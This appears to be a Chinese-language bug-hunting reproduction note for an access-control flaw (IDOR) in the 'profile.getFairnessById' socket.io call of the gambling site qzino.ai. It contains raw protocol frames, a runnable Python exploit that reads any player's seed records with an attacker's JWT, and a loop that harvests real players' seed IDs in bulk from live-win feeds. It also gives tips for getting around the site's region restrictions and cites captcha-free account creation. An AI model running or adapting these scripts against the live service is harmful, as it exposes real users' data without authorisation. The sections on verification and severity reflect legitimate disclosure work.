# qzino.ai profile.getFairnessById 水平越权（IDOR）复现

## 0. 结论（一句话）

socket.io RPC `profile.getFairnessById` 直接按请求体中的 `fairnessSeedId` 查库返回，
**服务端不校验该记录归属当前 JWT 用户**。任意已登录用户可读取任意玩家的
`clientSeed / hash / nextServerSeedHash / nonce / revealed`。

## 1. 前置条件

| 项 | 说明 |
|---|---|
| JWT | 任意有效登录态。本目标可用钱包签名 `auth.nonce`→`auth.sign` 免验证码建号（见 kb `qzino-ai-socketio-wallet-signup-no-recaptcha-account-mint`） |
| 目标 fairnessSeedId | Mongo ObjectId。可从公开链路收集：`betsHistory.getLiveWins {limit:N}` 拿他人注单 → `betsHistory.betDetails {betId, gameName}` 取其 `fairnessSeedId`；双账号自测时直接用 B 号自己的 |
| 网络 | 浏览器 UA + `Origin/Referer: https://qzino.ai`；出口 IP 不在站点 `is_restrict` 区域；本机有系统代理时必须 `requests(trust_env=False)` / `curl --noproxy '*'` |
| 协议 | Engine.IO v4 polling（`EIO=4&transport=polling`），默认命名空间，RPC 走 `42{"ackId":N}["event",{...}]` |

## 2. 协议交互序列（原始帧）

```text
# 1) 握手，取 sid
GET  /socket.io/?EIO=4&transport=polling
  → 0{"sid":"<sid>","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":20000,...}

# 2) 打开默认命名空间
POST /socket.io/?EIO=4&transport=polling&sid=<sid>     body: 40
GET  /socket.io/?EIO=4&transport=polling&sid=<sid>     → 40{"sid":"<sid>"}

# 3) 绑定身份：把自己 JWT 灌进 socket
POST ...&sid=<sid>
  body: 42{"ackId":1}["profile.token",{"token":"<JWT>","currency":"USDT","fingerprint":"<32hex>","tz":-480}]
GET  ...&sid=<sid>
  → 43{"ackId":1}[{"response":{"user":{"_id":"<自己 user id>",...}}}]

# 4) 基线：自己的种子
POST ... body: 42{"ackId":2}["profile.getFairness",{}]
GET  ... → 43{"ackId":2}[{"fairnessSeedId":"<自己的>","clientSeed":"d97db110...",...}]

# 5) 越权读取：传他人的 fairnessSeedId
POST ... body: 42{"ackId":3}["profile.getFairnessById",{"fairnessSeedId":"<受害者 seedId>"}]
GET  ... → 43{"ackId":3}[{
        "fairnessSeedId":"<受害者 seedId>",
        "fairnessVersion":2,
        "revealed":false,
        "hash":"b321...",
        "nextServerSeedHash":"b152...",
        "clientSeed":"dd0de24a...",
        "nonce":0
      }]
```

注意：polling 的一次 GET 可能返回多帧（用 `\x1e` 分隔），必须按 ackId 匹配，
不能只取第一行。

## 3. 可直接跑的脚本

```python
#!/usr/bin/env python3
# usage: python qzino_getfairness_idor.py <ATTACKER_JWT> <VICTIM_FAIRNESS_SEED_ID>
import json, re, sys, time, requests

BASE = "https://qzino.ai"
SIO  = BASE + "/socket.io/"
HDRS = {
    "User-Agent": ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
                   "AppleWebKit/537.36 (KHTML, like Gecko) "
                   "Chrome/131.0.0.0 Safari/537.36"),
    "Origin": BASE,
    "Referer": BASE + "/",
    "Content-Type": "text/plain;charset=UTF-8",
}

S = requests.Session()
S.trust_env = False          # 绕过本机系统代理（关键）

def handshake():
    r = S.get(SIO, params={"EIO": "4", "transport": "polling"},
              headers=HDRS, timeout=20)
    sid = json.loads(re.match(r"0(\{.*\})", r.text).group(1))["sid"]
    P = {"EIO": "4", "transport": "polling", "sid": sid}
    S.post(SIO, params=P, data="40", headers=HDRS, timeout=20)   # 打开默认 ns
    S.get(SIO, params=P, headers=HDRS, timeout=20)               # 丢掉 40{"sid":...}
    return P

def emit(P, ack_id, event, payload):
    body = "42" + json.dumps({"ackId": ack_id}) + json.dumps([event, payload])
    S.post(SIO, params=P, data=body, headers=HDRS, timeout=20)
    want = "43" + json.dumps({"ackId": ack_id})
    for _ in range(8):
        r = S.get(SIO, params=P, headers=HDRS, timeout=20)
        for line in r.text.split("\x1e"):
            if line.startswith(want):
                return json.loads(line[len(want):])[0]
        time.sleep(0.3)
    return None

def main():
    jwt, victim_seed = sys.argv[1], sys.argv[2]
    P = handshake()

    me = emit(P, 1, "profile.token", {
        "token": jwt, "currency": "USDT",
        "fingerprint": "0" * 32, "tz": -480})
    print("[*] profile.token ->", json.dumps(me, ensure_ascii=False)[:400])

    mine = emit(P, 2, "profile.getFairness", {})
    print("[*] my fairness  ->", json.dumps(mine, ensure_ascii=False)[:400])

    got = emit(P, 3, "profile.getFairnessById", {"fairnessSeedId": victim_seed})
    print("[+] victim record->", json.dumps(got, ensure_ascii=False))

    ok = bool(got) and got.get("fairnessSeedId") == victim_seed \
         and got.get("clientSeed") \
         and got.get("fairnessSeedId") != (mine or {}).get("fairnessSeedId")
    print("IDOR:", "CONFIRMED" if ok else "NOT CONFIRMED")
    if ok:
        print("  clientSeed        :", got.get("clientSeed"))
        print("  hash              :", got.get("hash"))
        print("  nextServerSeedHash:", got.get("nextServerSeedHash"))
        print("  nonce             :", got.get("nonce"))

if __name__ == "__main__":
    main()
```

## 4. 单账号批量收集受害者 fairnessSeedId

`betsHistory.getLiveWins` 返回的是**其他真实玩家**的实时中奖注单，里面带
`_id`(下注者) / `betId` / `gameName` 等；再用 `betDetails` 补全 seed 字段。
实际字段名以回显为准，先 dump 一条看结构再写循环：

```python
# 在 main() 里拿到 P 并 profile.token 之后
wins = emit(P, 10, "betsHistory.getLiveWins", {"limit": 20})
print(json.dumps(wins, ensure_ascii=False)[:800])   # 先确认字段名

ack = 100
for w in (wins or []):
    bet_id = w.get("betId") or w.get("_id")
    game   = w.get("gameName") or w.get("game")
    if not bet_id:
        continue
    d = emit(P, ack, "betsHistory.betDetails", {"betId": bet_id, "gameName": game})
    ack += 1
    print(w.get("user", {}).get("_id") if isinstance(w.get("user"), dict) else w.get("userId"),
          "->", (d or {}).get("fairnessSeedId"), (d or {}).get("clientSeed"))
    time.sleep(0.5)
```

拿到 seedId 后逐个喂给第 3 节的 `profile.getFairnessById` 即可定向读取。

## 5. 判据 / 阴性对照（必做）

1. **自己的基线**：`profile.getFairness` 返回的 `fairnessSeedId` 记下来。
2. **跨用户返回**：`profile.getFairnessById` 回的 `fairnessSeedId` 等于入参、
   且不等于自己的 → 说明按入参查库而非按会话取。
3. **双账号逐字段比对**（最强证据）：用 B 号自己 emit `profile.getFairness`，
   其 `clientSeed/hash/nextServerSeedHash/nonce` 应与 A 号越权读到的完全一致。
4. **横向负对照**：同类"按 id 取对象"的方法（`profile.getAccountHistory` /
   `kyc.getState` / `profile.getAddress` / `deposit.getFavoriteCurrencies`）
   注入同一他人 id 均无效——说明这是**单点缺失归属校验**，不是全局按 id 直取，
   报告里要写清范围，避免夸大。

## 6. 失败排查

| 现象 | 原因 / 处理 |
|---|---|
| HTTP 400/403，body 含 `is_restrict` | 出口 IP 落在站点限制区域，换出口（非受限地区） |
| ack 里 401 / 未授权、无 user | JWT 失效，或 `profile.token` 缺 currency/fingerprint/tz |
| ack 返回 null / 空对象 | seedId 不存在或已被清理；换一个从 `getLiveWins` 实取的 id |
| GET 读不到 `43{"ackId":N}` | 一帧多包，需按 `\x1e` 拆分并匹配 ackId；也可能需先 post 再 poll，中间 sleep |
| 走本机代理后全部异常 | `requests(trust_env=False)` 或 `curl --noproxy '*'` |
| 双账号对比"看起来一样" | 确认两账号 currency 相同；确认真的是两个不同 user._id |

## 7. 影响面

- 泄露他人 provably-fair 种子三元组（clientSeed / 服务端 hash / 下一轮 serverSeedHash / nonce），
  可结合公开的注单结果推算或验证他人下注序列、服务端种子轮换节奏。
- 与 `betsHistory.*` 的跨用户回显组合，无需任何受害者交互即可批量定向读取活跃玩家。
- 单点缺陷，不构成账号接管或资金写入；按中危记录。
